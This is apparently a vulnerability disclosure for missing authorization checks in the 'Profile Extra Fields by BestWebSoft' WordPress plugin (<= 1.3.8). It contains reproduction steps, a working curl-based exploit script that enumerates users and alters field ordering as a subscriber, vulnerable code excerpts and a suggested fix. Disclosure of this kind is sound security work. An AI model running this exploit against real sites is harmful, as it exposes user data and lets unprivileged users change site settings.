# Details

Title: Authenticated (Subscriber+) Broken Access Control in <b>"Profile Extra Fields by BestWebSoft"</b> Plugin for WordPress CMS</br>
Date: 2026-12-09</br>
Author: Danilo Albuquerque</br>
Vendor Homepage: https://wordpress.org</br>
Software Link: https://wordpress.org/download</br>
Version: WordPress 6.7</br>
Plugin's Name and Version: Profile Extra Fields by BestWebSoft 1.3.8</br>
Tested on: Google Chrome (Version 131 — macOS)</br>
CVE: Pending</br>

# PoC for Missing Authorization vulnerability in Profile Extra Fields by BestWebSoft <= 1.3.8

The plugin registers four AJAX handlers (`prflxtrflds_table_order`, `prflxtrflds_get_users`, `prflxtrflds_get_roles`, `prflxtrflds_get_fields_name`) that verify a nonce via `check_ajax_referer()` but do **not** check `current_user_can()`. The nonce is exposed on the user profile page (`profile.php`), which is accessible to **all logged-in users including subscribers**. This allows any authenticated user (Subscriber+) to:

- **Enumerate all WordPress users** (IDs and display names) — Information Disclosure
- **Modify profile field ordering** in the database — Broken Access Control (admin-only action)

**Note:** This is a different vulnerability from CVE-2023-4469, which covered the `prflxtrflds_export_file` function and was fixed in version 1.2.8.

## Steps to reproduce

1. Install WordPress and the Profile Extra Fields by BestWebSoft plugin (version <= 1.3.8);
2. Create a user with the **Subscriber** role;
3. Log in as the Subscriber and visit the Profile page (`/wp-admin/profile.php`);
4. Extract the nonce from the page source (`prflxtrflds_vars.prflxtrflds_nonce`);
5. Send a POST request to `/wp-admin/admin-ajax.php` with `action=prflxtrflds_get_users` and the nonce — it returns all users;
6. Send a POST request to `/wp-admin/admin-ajax.php` with `action=prflxtrflds_table_order` and the nonce — it modifies field ordering in the database.

## Exploit script

```bash
# Login as subscriber and get cookies
curl -c cookies.txt -L 'http://TARGET/wp-login.php' \
  -d 'log=SUBSCRIBER_USER&pwd=SUBSCRIBER_PASS&wp-submit=Log+In&testcookie=1' \
  -b 'wordpress_test_cookie=WP+Cookie+check'

# Extract nonce from profile page
NONCE=$(curl -s -b cookies.txt 'http://TARGET/wp-admin/profile.php' \
  | grep -o '"prflxtrflds_nonce":"[^"]*"' | sed 's/.*:"\([^"]*\)".*/\1/')

# Exploit 1: Enumerate all users
curl -s -b cookies.txt 'http://TARGET/wp-admin/admin-ajax.php' \
  -d "action=prflxtrflds_get_users&prflxtrflds_ajax_nonce_field=$NONCE"

# Exploit 2: Modify field ordering (admin-only write)
curl -s -b cookies.txt 'http://TARGET/wp-admin/admin-ajax.php' \
  -d "action=prflxtrflds_table_order&prflxtrflds_ajax_nonce_field=$NONCE&table_order=2,+1,+3&field_id=all"
```

## Screenshots below

1. The plugin is installed and activated (version 1.3.8):
![plugin_installed_active](screenshots/01_plugin_installed_active.jpg)

2. Logging in as a Subscriber user:
![login_as_subscriber](screenshots/02_login_as_subscriber.jpg)

3. Subscriber's profile page — where the nonce is exposed:
![subscriber_profile_page](screenshots/03_subscriber_profile_page.jpg)

4. PoC execution — Subscriber enumerates all users and modifies field ordering:
![poc_exploit_results](screenshots/04_poc_exploit_results.jpg)

# Vulnerable code

File: `profile-extra-fields/profile-extra-fields.php`

**AJAX handlers without capability check (lines 4372, 4432, 4447, 4474):**

```php
function prflxtrflds_table_order() {
    // Only checks nonce, no current_user_can()!
    check_ajax_referer( plugin_basename( __FILE__ ), 'prflxtrflds_ajax_nonce_field' );
    if ( isset( $_POST['table_order'] ) ) {
        // ... modifies field ordering in the database via $wpdb->update()
    }
}

function prflxtrflds_get_users() {
    // Only checks nonce, no current_user_can()!
    check_ajax_referer( plugin_basename( __FILE__ ), 'prflxtrflds_ajax_nonce_field' );
    $users = get_users(); // Returns ALL users
    // ...
}
```

**Nonce exposed on profile.php (line 4772):**

```php
function prflxtrflds_load_script() {
    // ...
    if ( 'user-edit.php' === $hook_suffix || 'profile.php' === $hook_suffix ) {
        prflxtrflds_enqueue_fields_styles(); // <-- exposes nonce to ALL logged-in users
    }
}
```

# Suggested fix

Add `current_user_can('manage_options')` at the top of each affected handler:

```php
function prflxtrflds_table_order() {
    if ( ! current_user_can( 'manage_options' ) ) {
        wp_send_json_error( 'Unauthorized' );
    }
    check_ajax_referer( plugin_basename( __FILE__ ), 'prflxtrflds_ajax_nonce_field' );
    // ...
}
```
